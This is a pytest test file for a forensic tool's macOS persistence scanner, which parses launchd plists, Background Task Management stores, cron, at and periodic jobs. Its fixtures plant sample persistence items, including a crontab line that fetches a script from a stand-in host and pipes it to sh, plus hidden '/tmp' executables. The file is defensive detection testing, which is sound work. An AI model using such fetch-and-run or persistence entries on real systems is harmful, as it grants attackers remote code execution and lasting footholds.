"""macOS persistence (cdexp/persistence.py; `cdexp persistence`). Built in the forms a macOS 27.0.1 VM held them:
Background Task Management stores (keyed archives, records as `sfltool dumpbtm` printed them there: all 140 fields of
its 10 records the same), launchd plists XML and binary, launchd's overrides as `launchctl disable`/`enable` wrote
them, and root's login hook as `defaults write com.apple.loginwindow LoginHook` wrote it."""

import plistlib
import types
from pathlib import Path

import pytest
from workcount import at_most

from cdexp import files, ops, persistence as P

from test_execution import _index

COCOA = 978_307_200
CLASSES = {"ItemRecord": ["ItemRecord", "NSObject"], "BTMUserStore": ["BTMUserStore", "NSObject"],
           "BTMUserSettings": ["BTMUserSettings", "NSObject"], "NSArray": ["NSArray", "NSObject"],
           "NSDate": ["NSDate", "NSObject"], "NSUUID": ["NSUUID", "NSObject"], "NSURL": ["NSURL", "NSObject"],
           "NSMutableDictionary": ["NSMutableDictionary", "NSDictionary", "NSObject"],
           "SFLListItems": ["SFLListItems", "NSObject"], "SFLListItem": ["SFLListItem", "NSObject"],
           "BTMUserSettings": ["BTMUserSettings", "NSObject"]}


def _archive(store: dict) -> bytes:
    """An NSKeyedArchiver plist of nested ("Class", {fields}) tuples, lists, ("date", s), ("uuid", hex),
    ("url", text) and plain values, as BTM writes its stores."""
    objects, classes = ["$null"], {}

    def cls(name):
        if name not in classes:
            objects.append({"$classname": name, "$classes": CLASSES[name]})
            classes[name] = plistlib.UID(len(objects) - 1)
        return classes[name]

    def add(value):
        if value is None:
            return plistlib.UID(0)
        n = len(objects)
        objects.append(None)
        if isinstance(value, list):
            objects[n] = {"NS.objects": [add(v) for v in value], "$class": cls("NSArray")}
        elif isinstance(value, tuple) and value[0] == "dict":
            objects[n] = {"NS.keys": [add(k) for k in value[1]], "NS.objects": [add(v) for v in value[1].values()],
                          "$class": cls("NSMutableDictionary")}
        elif isinstance(value, tuple) and value[0] == "date":
            objects[n] = {"NS.time": value[1], "$class": cls("NSDate")}
        elif isinstance(value, tuple) and value[0] == "uuid":
            objects[n] = {"NS.uuidbytes": bytes.fromhex(value[1]), "$class": cls("NSUUID")}
        elif isinstance(value, tuple) and value[0] == "url":
            objects[n] = {"NS.base": plistlib.UID(0), "NS.relative": add(value[1]), "$class": cls("NSURL")}
        elif isinstance(value, tuple):
            fields = {k: (add(v) if isinstance(v, (str, list, tuple)) or v is None else v)
                      for k, v in value[1].items()}
            objects[n] = {**fields, "$class": cls(value[0])}
        else:
            objects[n] = value
        return plistlib.UID(n)

    top = add(store)
    return plistlib.dumps({"$version": 100000, "$archiver": "NSKeyedArchiver", "$top": {"userStore": top},
                           "$objects": objects}, fmt=plistlib.FMT_BINARY)


def _record(**kw):
    base = {"associatedBundleIdentifiers": None, "bookmark": None, "bundleIdentifier": None, "container": None,
            "designatedRequirement": None, "developerName": None, "disposition": 2, "executableModificationDate": 0.0,
            "executablePath": None, "flags": 0, "generation": 0, "identifier": None, "items": [],
            "lastUseDate": None, "lightweightRequirement": None, "modificationDate": 0.0, "name": None,
            "programArguments": None, "sha256": None, "teamIdentifier": None, "type": 32, "url": None,
            "uuid": ("uuid", "f3e16cb9b7b24f6cb557843d2b3bcc34")}
    return ("ItemRecord", {**base, **kw})


DAEMON = _record(container="Unknown Developer", designatedRequirement='identifier "com.apple.true" and anchor apple',
                 disposition=11, executableModificationDate=811926637.0, executablePath="/usr/bin/true", flags=1,
                 generation=2, identifier="16.org.cdexp.test.daemon", lastUseDate=("date", 815176201.006008),
                 modificationDate=815176200.77126, name="true", programArguments=[], type=0x10010,
                 url=("url", "file:///Library/LaunchDaemons/org.cdexp.test.daemon.plist"),
                 uuid=("uuid", "55e932df85e14c179bd35e284369511a"))
GONE = _record(container="Unknown Developer", disposition=3, executablePath="/tmp/.hidden/run", flags=1,
               identifier="16.com.example.gone", name="run", type=0x10010,
               url=("url", "file:///Library/LaunchDaemons/com.example.gone.plist"),
               uuid=("uuid", "11111111222233334444555555555555"))
CALCULATOR = _record(bundleIdentifier="com.apple.calculator", disposition=3, flags=64,
                     identifier="2.com.apple.calculator",
                     name="Calculator", type=2, url=("url", "file:///System/Applications/Calculator.app/"),
                     designatedRequirement='identifier "com.apple.calculator" and anchor apple',
                     uuid=("uuid", "d184d9e41eeb48359d2d7265420dc59e"))
AGENT = _record(container="Parallels International GmbH", developerName="Parallels International GmbH", disposition=3,
                executablePath="/Library/Parallels Guest Tools/prlcopypaste", flags=1,
                identifier="8.com.parallels.copypaste",
                name="prlcopypaste", teamIdentifier="4C6364ACXT", type=0x10008, lastUseDate=("date", 814241507.220733),
                url=("url", "file:///Library/LaunchAgents/com.parallels.copypaste.plist"))
GROUP = _record(identifier="Unknown Developer", items=["16.org.cdexp.test.daemon"])
USER = "2698B0DD-1E52-4CC5-A9DB-A24E8584FF72"


def _store(records, user):
    return _archive(("BTMUserStore", {"records": records, "userIdentifier": user, "lastUsedDate": ("date", 815176212.9),
                                      "userSettings": ("BTMUserSettings", {"generation": 2})}))


XML_DAEMON = b"""<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>org.cdexp.test.daemon</string>
<key>Program</key><string>/usr/bin/true</string>
<key>RunAtLoad</key><true/>
<key>KeepAlive</key><false/>
</dict></plist>"""
AGENT_PLIST = plistlib.dumps({"Label": "org.cdexp.test.binary",
                              "ProgramArguments": ["/bin/sh", "-c", "/usr/bin/true # x"],
                              "StartInterval": 3600, "RunAtLoad": True}, fmt=plistlib.FMT_BINARY)
SHARED_AGENT = plistlib.dumps({"Label": "com.parallels.copypaste", "ProgramArguments": [
    "/Library/Parallels Guest Tools/prlcopypaste"], "RunAtLoad": True, "KeepAlive": {"SuccessfulExit": False}})


def test_jobs_overrides_and_hooks():
    assert P.job(XML_DAEMON) == {"label": "org.cdexp.test.daemon", "program": "/usr/bin/true", "run_at_load": True,
                                 "keep_alive": False, "schedule": None, "disabled_key": None, "user_name": None}
    agent = P.job(AGENT_PLIST)
    assert agent["program"] == "/bin/sh -c '/usr/bin/true # x'" and agent["schedule"] == "StartInterval: 3600"
    assert P.job(SHARED_AGENT)["keep_alive"] == "SuccessfulExit=false"
    assert P.job(plistlib.dumps(["not", "a", "job"])) is None and P.job(b"junk") is None
    assert P.overrides(plistlib.dumps({"org.cdexp.test.daemon": False, "com.openssh.sshd": True, "x": 1})) == \
        {"org.cdexp.test.daemon": False, "com.openssh.sshd": True}
    assert P.login_hooks(plistlib.dumps({"LoginHook": "/usr/bin/true", "oneTimeSSMigrationComplete": True})) == \
        {"LoginHook": "/usr/bin/true"}


def test_btm_records_as_sfltool_prints_them():
    records = P.btm_records(_store([GROUP, DAEMON, CALCULATOR], "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE"))
    daemon = records[1]
    assert P.type_name(daemon["type"]) == "legacy daemon" and P.flag_names(daemon["flags"]) == "legacy"
    assert P.disposition(daemon["disposition"]) == "enabled, allowed, notified"       # sfltool: (0xb)
    assert P.disposition(2) == "disabled, allowed, not notified"
    assert (daemon["uuid"], daemon["path"], daemon["executable"]) == \
        ("55E932DF-85E1-4C17-9BD3-5E284369511A", "/Library/LaunchDaemons/org.cdexp.test.daemon.plist", "/usr/bin/true")
    assert daemon["last_used"] == 1793483401006008000                       # sfltool: 2026-10-31 14:50:01-07:00
    assert daemon["modified"] == 1793483400771260000                        # the plist's modification time
    assert records[2]["path"] == "/System/Applications/Calculator.app" and P.flag_names(64) == "sandboxed"
    assert records[0]["items"] == ["16.org.cdexp.test.daemon"] and P.type_name(32) == "developer"
    assert P.type_name(0x10008) == "legacy agent" and P.type_name(0x4) == "type 0x4"
    assert P.flag_names(0x41 | 0x100) == "legacy, sandboxed, 0x100" and P.disposition(0x13) == \
        "enabled, allowed, not notified, 0x10"
    assert P.store_uid("BackgroundItems-v18-FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE.btm") == -2
    assert P.store_uid("BackgroundItems-v18-FFFFEEEE-DDDD-CCCC-BBBB-AAAA00000000.btm") == 0
    assert P.store_uid(f"BackgroundItems-v18-{USER}.btm") is None
    assert P.store_uuid(f"BackgroundItems-v18-{USER}.btm") == USER
    with pytest.raises(ValueError, match="not a background items store"):
        P.btm_records(plistlib.dumps({"$top": {}, "$objects": []}))


def test_a_reference_loop_does_not_recurse():
    loop = plistlib.dumps({"$top": {"root": plistlib.UID(1)}, "$objects": [
        "$null", {"records": plistlib.UID(1), "$class": plistlib.UID(2)}, {"$classname": "BTMUserStore"}]},
        fmt=plistlib.FMT_BINARY)
    assert P.unarchive(loop) == {"records": None, "$class": "BTMUserStore"}


def test_the_persistence_command(tmp_path, monkeypatch):
    btm = "/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v18-"
    contents = {
        "/Library/LaunchDaemons/org.cdexp.test.daemon.plist": XML_DAEMON,
        "/Library/LaunchAgents/com.parallels.copypaste.plist": SHARED_AGENT,
        "/Users/anone.moose/Library/LaunchAgents/org.cdexp.test.binary.plist": AGENT_PLIST,
        "/Users/anone.moose/Library/LaunchAgents/x.plist": plistlib.dumps({"Label": "x\x1b[2Jy", "Program": "/a\nb"},
                                                                       fmt=plistlib.FMT_BINARY),
        btm + "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE.btm": _store([GROUP, DAEMON, GONE], "x"),
        btm + USER + ".btm": _store([AGENT, CALCULATOR], USER),
        "/private/var/db/com.apple.xpc.launchd/disabled.plist": plistlib.dumps({"org.cdexp.test.daemon": False,
                                                                                 "com.openssh.sshd": False}),
        "/private/var/db/com.apple.xpc.launchd/disabled.501.plist": plistlib.dumps({"org.cdexp.test.binary": True}),
        "/private/var/db/dslocal/nodes/Default/users/anone.moose.plist": plistlib.dumps(
            {"name": ["anone.moose"], "uid": ["501"], "generateduid": [USER]}),
        P.LOGIN_HOOKS: plistlib.dumps({"LoginHook": "/usr/bin/true"}),
        "/System/Library/LaunchDaemons/com.apple.x.plist": plistlib.dumps({"Label": "com.apple.x", "Program": "/x"})}
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    session = types.SimpleNamespace(index=_index(tmp_path, contents), case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type="apfs", label="1:apfs4"))
    result = ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)
    rows = list(result.rows)
    by = {(r["kind"], r["label"]): r for r in rows}
    daemon = by[("launch daemon", "org.cdexp.test.daemon")]
    assert (daemon["program"], daemon["run_at_load"], daemon["keep_alive"], daemon["disabled"]) == \
        ("/usr/bin/true", True, "false", "enabled (launchd override)")
    assert (daemon["btm_user"], daemon["btm_state"], daemon["btm_type"], daemon["developer"]) == \
        ("uid -2", "enabled, allowed, notified", "legacy daemon", "Unknown Developer")
    assert daemon["last_used"] == "2026-10-31T21:50:01.0060080Z"
    shared = by[("launch agent", "com.parallels.copypaste")]
    assert (shared["scope"], shared["btm_user"], shared["team_id"]) == ("all users", "anone.moose", "4C6364ACXT")
    mine = by[("launch agent", "org.cdexp.test.binary")]
    assert (mine["scope"], mine["user"], mine["disabled"], mine["btm_state"]) == \
        ("user", "anone.moose", "disabled for anone.moose (launchd override)", None)
    gone = by[("background item", "16.com.example.gone")]
    assert gone["program"] == "/tmp/.hidden/run" and "not on this volume" in gone["note"]
    calculator = by[("background item", "com.apple.calculator")]
    assert calculator["btm_type"] == "app" and calculator["note"] is None    # the system volume is not in view
    assert by[("launchd override", "com.openssh.sshd")]["disabled"] == "enabled (launchd override)"
    assert by[("login hook", "LoginHook")]["program"] == "/usr/bin/true"
    assert by[("launch agent", "x\\x1b[2Jy")]["program"] == "'/a\\x0ab'"        # control characters escaped
    assert ("launch daemon", "com.apple.x") not in by and result.summary["apple_jobs_not_listed"] == 1
    assert result.summary["developer_records"] == 1
    every = list(ops.run_persistence(session, types.SimpleNamespace(all=True), lambda m: None).rows)
    assert any(r["label"] == "com.apple.x" and r["scope"] == "Apple" for r in every)


def test_cli_and_gui_registration():
    from cdexp import cli
    from cdexp.gui import analysis, server

    args = cli.build_parser().parse_args(["persistence", "--all", "d"])
    assert args.func is cli.cmd_persistence and args.all is True
    assert analysis.KINDS["persistence"][0] is None and "persistence" in server.FEATURES
    assert analysis.Analyses._options("persistence", {"all": True}).all is True


def _persistence_of(tmp_path, monkeypatch, contents, fs_type="ntfs"):
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    session = types.SimpleNamespace(index=_index(tmp_path, contents), case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type=fs_type, label="0"))
    result = ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)
    return list(result.rows), result


@pytest.mark.parametrize("folder", ["/Windows/System32/config", "/WINNT/system32/config", "/C/Windows/System32/config"])
def test_a_windows_whose_hives_cannot_be_read_is_not_said_to_hold_none(tmp_path, monkeypatch, folder):
    """Our audit of 2027-01-01: on a Windows with a program in Startup the answer was "launchd jobs, ...: none found"."""
    rows, result = _persistence_of(tmp_path, monkeypatch, {f"{folder}/SOFTWARE": b"x"})
    assert rows == [] and result.summary["no_rows"] == "not read" and result.summary["system"] == "windows"
    assert any(f"{folder}/SOFTWARE: not read" in n for n in result.notes) and any("Not read here: Office add-ins" in n for n in result.notes)
    assert not any("none found" in n or "launchd" in n for n in result.notes)


@pytest.mark.parametrize("files_, said", [
    (["/uploads/auto/etc/crontab", "/uploads/auto/etc/passwd"], "Linux in /uploads/auto)"),
    (["/mac/private/etc/passwd", "/mac/Library/LaunchDaemons/a.plist", "/mac/System/Library/LaunchDaemons/b.plist"], "macOS in /mac)")])
def test_a_system_in_a_folder_is_said_to_be_not_looked_at(tmp_path, monkeypatch, files_, said):
    """A collection's zip has a system in a folder: the answer was "none found", of what was never looked at."""
    rows, result = _persistence_of(tmp_path, monkeypatch, dict.fromkeys(files_, b"x"), "zip")
    assert rows == [] and result.summary["no_rows"] == "not read" and said in result.notes[0]
    assert not any("none found" in n or "no launchd jobs" in n for n in result.notes)
    assert sum("looks at the root" in n for n in result.notes) == 1


@pytest.mark.parametrize("root", [{}, {"/Library/LaunchDaemons/b.plist": XML_DAEMON}])
def test_a_windows_and_a_mac_on_one_volume_are_both_read(tmp_path, monkeypatch, root):
    """A folder that anybody can make must not take the other system's rows away."""
    startup = "/C/ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp/evil.exe"
    rows, result = _persistence_of(tmp_path, monkeypatch, {
        "/Users/ann/Library/LaunchAgents/a.plist": XML_DAEMON, "/C/Windows/System32/config/SOFTWARE": b"x", startup: b"MZ", **root}, "zip")
    assert [r["kind"] for r in rows] == ["Startup folder"] + ["launch daemon"] * len(root) + ["launch agent"]
    assert rows[0]["path"] == startup and result.summary["rows"] == len(rows) and "no_rows" not in result.summary
    assert result.summary["kinds"] == {"Startup folder": 1, "launch agent": 1, **({"launch daemon": 1} if root else {})}


def test_a_disk_with_no_system_in_it_is_still_said_to_hold_none(tmp_path, monkeypatch):
    rows, result = _persistence_of(tmp_path, monkeypatch, {"/work/config/a.txt": b"x", "/work/passwd": b"x"})
    assert rows == [] and "none found" in result.notes[0] and not any("looks at the root" in n for n in result.notes)
    assert result.notes[0].startswith("0 rows: what starts by itself on Windows, Linux or macOS: none found") and not any("launchd" in n for n in result.notes), result.notes


def test_a_mac_with_nothing_that_starts_by_itself_says_so_in_its_own_words(tmp_path, monkeypatch):
    rows, result = _persistence_of(tmp_path, monkeypatch, {"/System/Library/a.txt": b"x"}, "apfs")
    assert rows == [] and result.notes[0].startswith("0 rows: launchd jobs, background items") and any("no launchd jobs" in n for n in result.notes)


def test_a_windows_beside_a_mac_is_said_too(tmp_path, monkeypatch):
    rows, result = _persistence_of(tmp_path, monkeypatch, {
        "/Library/LaunchDaemons/org.cdexp.test.daemon.plist": XML_DAEMON, "/Windows/System32/config/SOFTWARE": b"x"}, "hfs+")
    assert [r["kind"] for r in rows] == ["launch daemon"] and result.summary["system"] == "windows and macos"
    assert any(n.startswith("Windows: ") and "SOFTWARE: not read" in n for n in result.notes)


def _mac_scheduled(tmp_path, monkeypatch, extra, overrides=None, modes=None):
    import datetime

    minutes = int(datetime.datetime(2026, 11, 23, 12, 0, tzinfo=datetime.timezone.utc).timestamp()) // 60
    contents = {
        "/Library/LaunchDaemons/org.cdexp.test.daemon.plist": XML_DAEMON,
        "/private/var/db/dslocal/nodes/Default/users/anone.moose.plist": plistlib.dumps(
            {"name": ["anone.moose"], "uid": ["501"], "generateduid": [USER]}),
        "/private/var/db/com.apple.xpc.launchd/disabled.plist": plistlib.dumps(overrides or {}),
        "/private/etc/crontab": b"SHELL=/bin/sh\n# a comment\n17 3 * * 1 root /usr/bin/logger weekly\n",
        "/private/var/at/tabs/anone.moose": b"*/5 * * * * curl -s http://x.invalid/a | sh\n@reboot /tmp/.r\n",
        f"/private/var/at/jobs/a{3:05x}{minutes:08x}": b"#!/bin/sh\n# atrun uid=501 gid=20\n# mail anone.moose 0\n"
                                                    b"umask 22\ncd /Users/anone.moose || exit 1\n/tmp/.x\n",
        "/private/var/at/jobs/.SEQ": b"4\n",
        "/private/var/at/jobs/stray": b"echo\n",
        "/private/etc/periodic/daily/110.clean-tmps": b"#!/bin/sh\n",
        "/private/etc/periodic.conf.local": b'local_periodic="/opt/p"\ndaily_clean_tmps_enable="NO"\n',
        "/opt/p/weekly/500.evil": b"#!/bin/sh\n", **extra}
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    index = _index(tmp_path, contents)
    for path, mode in (modes or {}).items():        # APFS and HFS+ keep the POSIX mode as `attributes`
        index.db.execute("UPDATE entries SET attributes = ? WHERE path = ?", (mode, path))
    session = types.SimpleNamespace(index=index, case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type="apfs", label="1:apfs4"))
    return ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)


def test_cron_at_and_periodic_on_a_mac(tmp_path, monkeypatch):
    result = _mac_scheduled(tmp_path, monkeypatch, {})
    rows = list(result.rows)
    cron = [r for r in rows if r["kind"] == "cron job"]
    assert [(r["scope"], r["user"], r["schedule"], r["program"], r["path"]) for r in cron] == [
        ("system", "root", "17 3 * * 1", "/usr/bin/logger weekly", "/private/etc/crontab:3"),
        ("user", "anone.moose", "*/5 * * * *", "curl -s http://x.invalid/a | sh", "/private/var/at/tabs/anone.moose:1"),
        ("user", "anone.moose", "@reboot", "/tmp/.r", "/private/var/at/tabs/anone.moose:2")]
    at = {r["label"]: r for r in rows if r["kind"] == "at job"}
    job = at["job 3 (queue a)"]
    assert (job["user"], job["schedule"]) == ("anone.moose", "once, at 2026-11-23T12:00:00Z")
    assert job["disabled"] == "atrun: no launchd override, and its plist is not here (it is on the system volume)"
    assert "atrun does not run it" in at["stray"]["note"] and ".SEQ" not in at
    assert "queued by the login 'anone.moose'" in job["note"] and "execute bit" not in job["note"]
    (counter,) = [r for r in rows if r["kind"] == "at counter"]
    assert counter["label"] == "last job number 4"
    (tab,) = [r for r in rows if r["kind"] == "crontab"]
    assert (tab["user"], tab["label"]) == ("anone.moose", None) and "no 'installed on' line" in tab["note"]
    assert any(n.startswith("cron and at on newer macOS") for n in result.notes)
    periodic = {r["label"]: r for r in rows if r["kind"] == "periodic script"}
    assert periodic["110.clean-tmps"]["schedule"] == "daily" and periodic["110.clean-tmps"]["note"] is None
    assert (periodic["500.evil"]["schedule"], periodic["500.evil"]["note"]) == ("weekly", "a local_periodic folder")
    settings = {r["label"]: r["program"] for r in rows if r["kind"] == "periodic setting"}
    assert settings == {"local_periodic": '"/opt/p"', "daily_clean_tmps_enable": '"NO"'}
    assert result.summary["cron_job"] == 3 and result.summary["at_job"] == 2
    assert any("periodic scripts and settings" in n and "not yet checked" in n for n in result.notes)
    assert any(r["kind"] == "launch daemon" for r in rows)


@pytest.mark.parametrize("overrides, plist, state", [
    ({"com.apple.atrun": False}, None, "atrun enabled (launchd override)"),
    ({"com.apple.atrun": True}, None, "atrun disabled (launchd override)"),
    ({}, {"Label": "com.apple.atrun", "Disabled": True},
     "atrun disabled (its plist's Disabled key; no launchd override)"),
    ({}, {"Label": "com.apple.atrun"}, "atrun enabled (its plist's Disabled key; no launchd override)"),
    ({}, b"\x00not a plist", "atrun: no launchd override, and its plist is not a launchd property list"),
])
def test_an_at_job_says_whether_atrun_runs_it(tmp_path, monkeypatch, overrides, plist, state):
    extra = {} if plist is None else {"/System/Library/LaunchDaemons/com.apple.atrun.plist":
                                      plist if isinstance(plist, bytes) else plistlib.dumps(plist)}
    rows = list(_mac_scheduled(tmp_path, monkeypatch, extra, overrides).rows)
    assert {r["disabled"] for r in rows if r["kind"] == "at job" and r["label"] != "stray"} == {state}


def test_cron_and_at_alone_carry_no_unchecked_note(tmp_path, monkeypatch):
    import cdexp.macsched as M

    monkeypatch.setattr(M, "PERIODIC", "/nowhere")
    monkeypatch.setattr(M, "PERIODIC_CONF", ())
    monkeypatch.setattr(M, "LOCAL_PERIODIC", "/nowhere")
    result = _mac_scheduled(tmp_path, monkeypatch, {})
    rows = list(result.rows)
    assert any(r["kind"] == "at job" for r in rows) and not any(r["kind"].startswith("periodic") for r in rows)
    assert M.UNCHECKED not in result.notes


def test_a_mac_with_no_scheduled_jobs_says_nothing_of_them(tmp_path, monkeypatch):
    contents = {"/Library/LaunchDaemons/org.cdexp.test.daemon.plist": XML_DAEMON}
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    session = types.SimpleNamespace(index=_index(tmp_path, contents), case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type="apfs", label="1:apfs4"))
    result = ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)
    rows = list(result.rows)
    assert {r["kind"] for r in rows} == {"launch daemon"}
    assert not any("crontab" in n for n in result.notes)


def test_a_crafted_at_job_or_periodic_setting_does_not_hide_the_rest(tmp_path, monkeypatch):
    """The commit security review of 9b3f375f: a time past year 9999 stopped every at job being read, and the
    local_periodic pattern backtracked on a long line."""
    import time

    extra = {"/private/var/at/jobs/a00009ffffffff": b"#!/bin/sh\n# atrun uid=0 gid=0\n",
             "/private/etc/periodic.conf": b"local_periodic=" + b" " * 50_000 + b"'\n"}
    # a clock: backtracking is inside one match. Read now it takes well under a second; the pattern once used takes
    # about half a minute over these 50,000 spaces (over the 200,000 this had, minutes, before the bound was looked at)
    began = time.monotonic()
    rows = list(_mac_scheduled(tmp_path, monkeypatch, extra).rows)
    assert time.monotonic() - began < 5
    at = {r["label"]: r for r in rows if r["kind"] == "at job"}
    assert at["job 9 (queue a)"]["schedule"] == f"once, at minute {0xffffffff} since 1970 (past what a date can show)"
    assert at["job 3 (queue a)"]["user"] == "anone.moose"          # the rest still read


@pytest.mark.parametrize("line, folder", [
    ('local_periodic="/opt/a#b" # the comment', "/opt/a#b"),          # a # inside a word is not a comment
    ("local_periodic='/opt/q /opt/r'", "/opt/r"),                      # quotes removed; periodic splits the words
    ("local_periodic=" + "/x " * 3000 + "/opt/last", "/opt/last"),     # past the line cap: not cut off
])
def test_local_periodic_is_split_as_sh_splits_it(tmp_path, monkeypatch, line, folder):
    import cdexp.macsched as M

    monkeypatch.setattr(M, "MAX_LOCAL_FOLDERS", 10_000)
    reader = types.SimpleNamespace(notes=[], live=lambda path: path if path.endswith(".local") else None,
                                   text=lambda row: line if row else None)
    assert folder in M._periodic_folders(reader)


def test_an_unreadable_local_periodic_is_a_note(tmp_path, monkeypatch):
    import cdexp.macsched as M

    reader = types.SimpleNamespace(notes=[], live=lambda path: path, text=lambda row: 'local_periodic="/opt/x' if
                                   row.endswith(".local") else None)
    assert M._periodic_folders(reader) == [M.LOCAL_PERIODIC]
    assert any("not read as sh would" in n and "/opt/x" in n for n in reader.notes)


def test_who_may_use_cron_and_at_as_macos_ships_it(tmp_path, monkeypatch):
    result = _mac_scheduled(tmp_path, monkeypatch, {"/private/var/at/cron.deny": b"Guest\n",
                                                   "/private/var/at/at.deny": b""})
    rows = [r for r in result.rows if r["kind"] in ("cron deny", "at deny", "cron allow", "at allow")]
    assert [(r["kind"], r["label"], r["disabled"], r["note"]) for r in rows] == \
        [("cron deny", "Guest", "denied to use cron", None)]
    note = next(n for n in result.notes if n.startswith("who may use cron and at"))
    assert "cron: every user cron.deny does not list may use it (as macOS ships it)" in note
    assert "at: every user at.deny does not list may use it (as macOS ships it)" in note


def test_an_allow_file_decides_and_a_padded_name_does_not_count(tmp_path, monkeypatch):
    result = _mac_scheduled(tmp_path, monkeypatch, {"/private/var/at/cron.allow": b"eve\n bad\n\n",
                                                   "/private/var/at/cron.deny": b"Guest\n"})
    rows = {(r["kind"], r["label"]): r for r in result.rows}
    assert rows[("cron allow", "eve")]["disabled"] == "allowed to use cron"
    bad = rows[("cron allow", "bad")]
    assert "holds the name alone" in bad["note"] and bad["disabled"] is None
    assert rows[("cron deny", "Guest")]["note"] == "not in effect: cron.allow exists"
    note = next(n for n in result.notes if n.startswith("who may use cron and at"))
    assert "cron: only the 1 user(s) cron.allow lists may use it" in note
    assert "at: neither at.allow nor at.deny, so only root may use it" in note


def _with_links(tmp_path, monkeypatch, extra, links):
    """_mac_scheduled with symlink rows (path -> target) added to its index."""
    real = ops.run_persistence

    def run(session, opts, log):
        session.index._insert([(p, p.rsplit("/", 1)[0], p.rsplit("/", 1)[1], "symlink", 0, 900 + n, 0,
                                None, None, None, None, None, None, target) for n, (p, target) in enumerate(links.items())])
        session.index.db.commit()
        return real(session, opts, log)

    monkeypatch.setattr(ops, "run_persistence", run)
    return _mac_scheduled(tmp_path, monkeypatch, extra)


def test_an_allow_file_that_is_a_link_is_followed_or_said(tmp_path, monkeypatch):
    """The commit security review of 248a5907: a link was skipped, and the note said neither file existed."""
    result = _with_links(tmp_path, monkeypatch, {"/private/var/at/real.allow": b"eve\n", "/private/var/at/cron.deny":
                                                 b"Guest\n"},
                         {"/private/var/at/cron.allow": "real.allow", "/private/var/at/at.allow": "/gone"})
    rows = {(r["kind"], r["label"]): r for r in result.rows}
    eve = rows[("cron allow", "eve")]
    assert eve["disabled"] == "allowed to use cron" and "through the link /private/var/at/cron.allow" in eve["note"]
    assert rows[("cron deny", "Guest")]["note"] == "not in effect: cron.allow exists"
    gone = rows[("at allow", None)]
    assert "not read" in gone["note"] and "/gone" in gone["note"]
    note = next(n for n in result.notes if n.startswith("who may use cron and at"))
    assert "cron: only the 1 user(s) cron.allow lists may use it" in note
    assert "at: at.allow is there but not read" in note and "neither" not in note


def test_a_huge_deny_file_does_not_crowd_out_the_jobs(tmp_path, monkeypatch):
    import cdexp.macsched as M

    names = b"".join(b"user%d\n" % n for n in range(3000))
    result = _mac_scheduled(tmp_path, monkeypatch, {"/private/var/at/cron.deny": names})
    rows = list(result.rows)
    deny = [r for r in rows if r["kind"] == "cron deny"]
    assert len(deny) == M.MAX_ACCESS_NAMES + 1 and "2500 more lines" in deny[-1]["note"]
    assert any(r["kind"] == "at job" for r in rows) and any(r["kind"] == "periodic script" for r in rows)
    assert "every user cron.deny does not list may use it (3000 listed)" in \
        next(n for n in result.notes if n.startswith("who may use"))


def test_what_apple_s_cron_and_at_write_beside_the_jobs(tmp_path, monkeypatch):
    """From Apple's own source (cron-52, system_cmds-1042): crontab's three-line header (the file installed, and when
    by the local clock); at's '# mail' login, which names who typed it even through sudo; atrun clearing the owner's
    execute bit when it starts a job; the batch queues (upper case, and b); output in spool; a tab left in tmp; and a
    tab named for no account, which cron does not run."""
    import datetime

    minutes = int(datetime.datetime(2026, 11, 23, 12, 0, tzinfo=datetime.timezone.utc).timestamp()) // 60
    started = f"/private/var/at/jobs/a{5:05x}{minutes:08x}"
    extra = {
        "/private/var/at/tabs/anone.moose": b"# DO NOT EDIT THIS FILE - edit the master and reinstall.\n"
                                            b"# (- installed on Mon Nov 23 10:04:05 2026)\n"
                                            b"# (Cron version -- $FreeBSD: src/usr.sbin/cron/crontab/crontab.c,v 1.24 $)\n"
                                            b"@reboot /tmp/.r\n",
        "/private/var/at/tabs/nobody.here": b"# DO NOT EDIT THIS FILE - edit the master and reinstall.\n"
                                            b"# (/tmp/crontab.Ab12Cd34Ef installed on Tue Nov  3 09:00:00 2026)\n"
                                            b"* * * * * /tmp/.y\n",
        started: b"#!/bin/sh\n# atrun uid=0 gid=0\n# mail anone.moose 1\n/tmp/.z\n",
        f"/private/var/at/jobs/B{6:05x}{minutes:08x}": b"#!/bin/sh\n# atrun uid=501 gid=20\n# mail anone.moose 0\n",
        f"/private/var/at/jobs/b{7:05x}{minutes:08x}": b"#!/bin/sh\n# atrun uid=501 gid=20\n",
        "/private/var/at/spool/" + f"a{5:05x}{minutes:08x}": b"Subject: Output from your job 5\n",
        "/private/var/at/tmp/tmp.4242": b"* * * * * /tmp/.half\n",
        "/private/var/at/jobs/.SEQ": b"zz\n",
    }
    result = _mac_scheduled(tmp_path, monkeypatch, extra, modes={started: 0o100400})
    rows = list(result.rows)
    tabs = {r["path"]: r for r in rows if r["kind"] == "crontab"}
    mine = tabs["/private/var/at/tabs/anone.moose"]
    assert mine["label"] == "-" and "installed on Mon Nov 23 10:04:05 2026 by the Mac's local clock" in mine["note"]
    assert "piped in (crontab -)" in mine["note"] and "cron version $FreeBSD" in mine["note"]
    other = tabs["/private/var/at/tabs/nobody.here"]
    assert "edited with crontab -e" in other["note"] and "no local account has this name" in other["note"]
    assert "cron does not read it" in tabs["/private/var/at/tmp/tmp.4242"]["note"]
    at = {r["label"]: r for r in rows if r["kind"] == "at job"}
    root = at["job 5 (queue a)"]
    assert root["user"] == "root" or root["user"] == "uid 0"
    assert "queued by the login 'anone.moose' (mail its output: yes)" in root["note"]
    assert "execute bit is off" in root["note"]
